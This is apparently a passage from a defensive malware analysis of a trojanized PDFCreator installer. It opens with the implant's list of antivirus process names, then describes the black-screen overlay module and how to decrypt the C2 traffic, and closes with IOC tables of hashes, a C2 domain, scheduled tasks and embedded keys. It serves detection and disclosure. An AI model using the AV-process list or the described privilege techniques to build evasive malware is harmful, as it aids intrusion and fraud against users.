BullGuard [1]: mgui.exe
CBlaster [1]: blss.exe
CMC [1]: cmctrayicon.exe
COMODO [1]: cfp.exe
ClamAV [1]: freshclam.exe
ClamWin Portable [1]: clamwin.exe
Command AntiVirus for NT Server [1]: avinitnt.exe
Coranti2012 [1]: coranticontrolcenter32.exe
CyberLink Corp. [1]: cdp.exe
Cylance [1]: cylancesvc.exe
DrWeb CureIT [1]: cureit.exe
ESET-NOD32 [1]: ecls.exe
EUNIVERSE INC [1]: keenvalue.exe
Emsisoft [1]: a2cmd.exe
Endgame [1]: endgame.exe
Ewido Security Suite [1]: ewidoctrl.exe
Exact Advertising [1]: brasil.exe
Exact Advertising SpyWare [1]: bargains.exe
EzulaInc [1]: mmod.exe
F-PROT Antivirus [1]: fprottray.exe
F-Prot Antivirus OnDemand [1]: fp-win.exe
F-secure [1]: fsbwsys.exe
FastUsr [1]: fast.exe
G DATA SOFTWARE AG [1]: avkpop.exe
G Data备份服务 [1]: avkbackupservice.exe
G Data安全软件客户端 [1]: avk.exe
G Data扫描器 [1]: gdscan.exe
G Data杀毒代理 [1]: avkproxy.exe
GData安全防护软件 [1]: avkcl.exe
Grokster [1]: bpc.exe
IKARUS [1]: guardnt.exe
Immunet [1]: iptray.exe
Inet Delivery [1]: intdel.exe
Infus Dialer [1]: infus.exe
Integrated Search Technologies [1]: powerscan.exe
Integrated Search Technologies Spyware [1]: mscache.exe
Intercort Systems [1]: launcher.exe
Kapersky [1]: kazza.exe
Kerio MailServer [1]: avserver.exe
MKS Toolkit for Win3 [1]: sh.exe
McAfee(迈克菲-可能为Trellix) VirusScan [1]: alogserv.exe
MicroSmarts Enterprise Component [1]: showbehind.exe
Motive Communications [1]: cfd.exe
Msviewparasite [1]: infwin.exe
Mustek [1]: atwatch.exe
NSIS [1]: au.exe
Norman个人防火墙 [1]: npfmsg.exe
Norton AntiVirus [1]: advchk.exe
Norton AntiVirus Quarantine Console [1]: qconsole.exe
Norton Internet Security [1]: qserver.exe
Norton(赛门铁克)诺顿杀毒 [1]: ns.exe
NortonAntiVirus [1]: poproxy.exe
OdysseusMarketingInc [1]: mscman.exe
OfficeScanNT [1]: ofcpfwsvc.exe
OpiStat [1]: prmt.exe
Outpost [1]: outpostinstall.exe
OutpostFirewall [1]: op_mon.exe
PAL PC Spy [1]: run32dll.exe
PSafe Tecnologia [1]: safeweb.exe
Palo Alto Networks [1]: paninstaller.exe
Panda Antivirus Module [1]: iface.exe
Panda Security [1]: pavsched.exe
Panda Software Aplication [1]: avltmain.exe
PanicWare [1]: dpps2.exe
PrizeSurfer [1]: rcsync.exe
Prizesurfer [1]: prizesurfer.exe
PromulGate SpyWare [1]: pgmonitr.exe
ProtectX [1]: protectx.exe
QQ电脑管家 [1]: qqpcrtp.exe
RapidBlaster [1]: rb32.exe
RationalClearCase [1]: ethereal.exe
Real-time Virus Scanner [1]: rtvscn95.exe
Realmon [1]: realmon.exe
Rising [1]: rsmgrsvc.exe
Rising(瑞星防火墙) [1]: rfwmain.exe
SPHINX防火墙 [1]: sphinx.exe
ShadowDefender [1]: defenderdaemon.exe
Silicon Integrated Systems Corporation [1]: htpatch.exe
Simplysup [1]: trjscan.exe
Sophos [1]: swnetsup.exe
Sophos Anti-Virus [1]: savmain.exe
Sophos AutoUpdate Service [1]: alsvc.exe
Sophos Clean Service [1]: sophoscleanm64.exe
Sophos Device Control Service [1]: sdcservice.exe
Sophos Endpoint Defense Service [1]: sedservice.exe
Sophos FIM [1]: sophosfimservice.exe
Sophos MCS Agent [1]: mcsagent.exe
Sophos MCS Client [1]: mcsclient.exe
Sophos System Protection Service [1]: sspservice.exe
Sophos Web Control Service [1]: swc_service.exe
Spybot [1]: spybotsd.exe
Spyware Doctor [1]: sdhelp.exe
Symantec Shared诺顿邮件防火墙软件 [1]: sndsrvc.exe
Symantec(赛门铁克)(赛门铁克) [1]: symcorpui.exe
Sysinternals [1]: processmonitor.exe
System Soap Pro [1]: soap.exe
System file checker [1]: sfc.exe
TamoSoft [1]: cv.exe
Tencent [1]: qqpcmgr.exe
The Cleaner [1]: cleaner8.exe
ThunderBYTE [1]: tbscan.exe
TimeCalende [1]: tc.exe
Tiny Personal Firewall [1]: amon.exe
TitanHide [1]: titanin.exe
Total Velocity Spyware [1]: msmgt.exe
Urlblaze.com [1]: iedriver.exe
U盘杀毒专家 [1]: usbkiller.exe
VBA32 [1]: vba32lder.exe
Verizon [1]: fpwin.exe
VirusBuster Professional [1]: vbcmserv.exe
VirusChaser [1]: vcrmon.exe
W32/Datom-A [1]: msvxd.exe
Windows Defender [1]: msascuil.exe
Windows Defender SmartScreen [1]: smartscreen.exe
Windows Trojans Inspector [1]: ldscan.exe
WurldMediaInc [1]: mostat.exe
Zoner [1]: zpstray.exe
a-squared杀毒 [1]: a2guard.exe
e-Trust Antivirus [1]: ezantivirusregistrationcheck.exe
eScorcher反病毒 [1]: supporter5.exe
ewido [1]: guard.exe
zabbix agen端 [1]: zabbix_agentd
云锁客户端 [1]: pc.exe
亚信DS服务端 [1]: deep security manager.exe
亚信安全服务器深度安全防护系统 [1]: notifier.exe
卡巴斯基互联网安全套装 [1]: rescue32.exe
发现S-U [1]: servudaemon.exe
可牛杀毒 [1]: knsdtray.exe
在扫1433 [1]: 1433.exe
在爆破 [1]: dub.exe
墨者安全专家 [1]: ananwidget.exe
天擎EDRAgent [1]: 360entclient.exe
天网防火墙 [1]: pfw.exe
奇安信统一服务器安全 [1]: nuboshendpoint.exe
安博士 [1]: patray.exe
安博士V3 [1]: v3svc.exe
小红伞杀毒 [1]: avira.exe
巨盾网游安全盾 [1]: gg.exe
微点主动防御 [1]: mpmon.exe
木马猎手 [1]: trojanhunter.exe
江民杀毒 [1]: kvmonxp.exe
流量矿石 [1]: miner.exe
百度卫士-主进程 [1]: baiduansvx.exe
百度杀毒-托盘进程 [1]: baidusdtray.exe
绿鹰安全精灵 [1]: adam.exe
网游保镖 [1]: guardgui.exe
网络病毒克星 [1]: webscanx.exe
联想电脑管家 [1]: lavservice.exe
腾讯系监控 [1]: secu-tcs-agent
诺顿磁盘医生 [1]: ndd32.exe
贝壳云安全 [1]: beikesan.exe
赛门铁克 [1]: ccevtmgr.exe
超级巡警 [1]: ast.exe
金山卫士 [1]: ksafe.exe
金山网盾 [1]: kswebshield.exe
金山网镖 [1]: kpfwtray.exe
阿里云-云盾 [1]: alisecguard.exe
阿里云监控 [1]: cmsgoagent.windows-amd64.
风云防火墙 [1]: fyfirewall.exe
</pre>

</details>

### Auxiliary modules

- `privescreen` (window class `VmBaseToolPriveScreen`): shows a black window on top of everything. To stay above all windows it duplicates the `winlogon` token (`SeTcbPrivilege`), sets `UIAccess` and relaunches itself with `-m privescreen --duration N --uiaccess` through `CreateProcessAsUser`. This is typical of fraud scenarios where the operator works on the machine while the user just sees a black screen.
- `pystreams`: captures the screen in BGRA, converts it to I420 (FFmpeg swscale) and encodes it in low-latency H.264. It uses the hardware encoder if available (NVENC, QuickSync, AMF), otherwise libx264 or OpenH264.

## Decrypting C2 traffic

Because the key comes from a constant (`ENCRYPT_SALT`), it is the same for all the implants of this configuration. So once the TLS layer is removed (via the `ws://` fallback, a TLS-intercepting proxy, or session keys from the endpoint), any capture can be decrypted offline.

## Developer indicators

Some technical indicators about the developer, this is not an attribution :

- Build paths: `C:\Users\OTRIHN\Documents\helloworld\clients\prod-v5.17.5\` (zippal) and `C:\Users\Administrator\Documents\python39\` (privescreen, pystreams). The `clients` folder suggests different builds per customer or per campaign.
- Language: the AV list uses Simplified Chinese labels (for example 360杀毒, 卡巴斯基 for Kaspersky, 小红伞 for Avira, 猎鹰 for CrowdStrike) and focuses on the Chinese ecosystem (360, Huorong, Tencent, Rising, Baidu, SafeDog, D盾).
- Maturity: version numbers (5.17.x), modular design, custom protocol (with a KCP implementation), two UAC bypasses with a check before, Tarrask persistence. It's clearly a tool developed and maintained over time.

## Indicators of compromise

### Delivered files

| Item | MD5 | SHA-256 |
|---|---|---|
| Installer `PDFCreator-6_3_1-Setup.exe` (served by the official download page, unsigned, ~200 MB vs 147 MB listed) | `7e4bb886a6c5875c729007d05bf514a0` | `53366338d258b8538ec1e7c673655de7ef11e73de5053d1173e217a00351ff27` |
| Launcher `PDFCreatorSetup.exe` | `f3ff40058b01ff3da48198dd12ff80e6` | `8087115e9491a22b4a40826943d94fb0aeedbcf28adaca15551f795f70cd538b` |
| Payload `gadget.7z` | `9ac6adc1dc4be8444cf59d2f85196dda` | `a0d647b710220d125ab6c93f8844c5d318c5dbda9e2aef7a47afba8bab747cc1` |

### Components extracted from `gadget.7z` (SHA-256)

| File | SHA-256 |
|---|---|
| `zippal/__init__.py` | `93b5bf4826782d8973f4faad5a8574fd53a6bd03d143a93a17cbeae11d055f65` |
| `zippal/eve.py` | `dc7abf50885ff32ae657a51ecb25c3e0034b558f0713cfe531558f583c09140d` |
| `zippal/eve-2.py` | `16ec05399ccae92ff77cf2078237f9aafb8534d6bb71f8eb94938f456d137765` |
| `pytorch_rua/__init__.py` | `c694030714030fd9200b34a439bcb45a20a0d44f9054dde56e49013d6e404522` |
| `sitecustomize.pyc` | `ebb8d3ae1e08c342701ff1339fd2be580168dba1ac300b39a01ff289997523e1` |
| `winwheel/client.py` | `25e58961e194296c993140820507ac4d31fe2bd169c7a043630349416679c2eb` |
| `privescreen/__init__.pyc` | `8f0e358b7818270be10a1a2ad8e39845bc5b6bab1a880e4200628ad915a91989` |
| `privescreen/__main__.pyc` | `22877cae1d311d4c3a764a8a88dfea84edd5000d49f816a26515ccd29a728751` |
| `privescreen/_win32.pyc` | `be50a4ec0a650a6d341e510b4a3beff765ad8481985f5651b15db67b4f112714` |
| `pystreams/manager.pyc` | `d3fe0f81bb49808870a0450179b302a01fa59479841f48d0f6cf2863b801afb3` |

### Network

| Indicator | Description |
|---|---|
| `d137ukgg9ynlmn[.]cloudfront[.]net` | C2 (Amazon CloudFront distribution) |
| `wss://d137ukgg9ynlmn[.]cloudfront[.]net/api/git` | WebSocket endpoint; `ws://` fallback |
| `127.0.0.1:3660` (or 13660, 23660, 33660, 43660, 53660) | Local implant listener (replies `ok.....`) |

### Host

| Indicator | Description |
|---|---|
| `C:\Program Files\PDFCreator\python\` | Implant Python environment (absent from official installs) |
| `...\python\Lib\site-packages\{zippal,pytorch_rua,winwheel,privescreen,pystreams}\` | Malicious modules |
| `...\python\Lib\site-packages\sitecustomize.pyc` | Auto-start trigger |
| `...\python\<USERNAME>.info` (fallback: `.machine_id` next to the script) | Implant UUID |
| `%TEMP%\pdfcreator_postinstall.log` | Launcher log |
| `%TEMP%\<8 chars>.<3 chars>\PDFCreatorSetup.real.exe` | Legitimate setup renamed by the attacker |
| Task `DefualtAutoUpdateForWindows` | Hidden persistence (no `SD` value under `TaskCache\Tree`); action ID `UpdateService`, start boundary `2025-10-10T12:00:00` |
| Tasks `GoogleCacheClearServices`, `SysUpd_tmp_task_add` | Transient tasks (cleanup, UAC bypass); cleanup action ID `DO NOTHING`, start boundary `2022-01-01T00:00:00` |
| `pythonw.exe -m zippal` / `-m pytorch_rua` | Payload install command lines |
| Window class `VmBaseToolPriveScreen` | Operator black-screen overlay |

### Embedded secrets

| Secret | Value |
|---|---|
| Archive password | `123qweQWE` |
| `VKEY` | `20262e6e1ab73a32c9ada16569ea262b` |
| `ENCRYPT_SALT` | `58f62994e4738cd5134268acfe5dc4f8` |
| Derived AES-GCM key | `a8225cdafa9276a937057488167b36d2` |
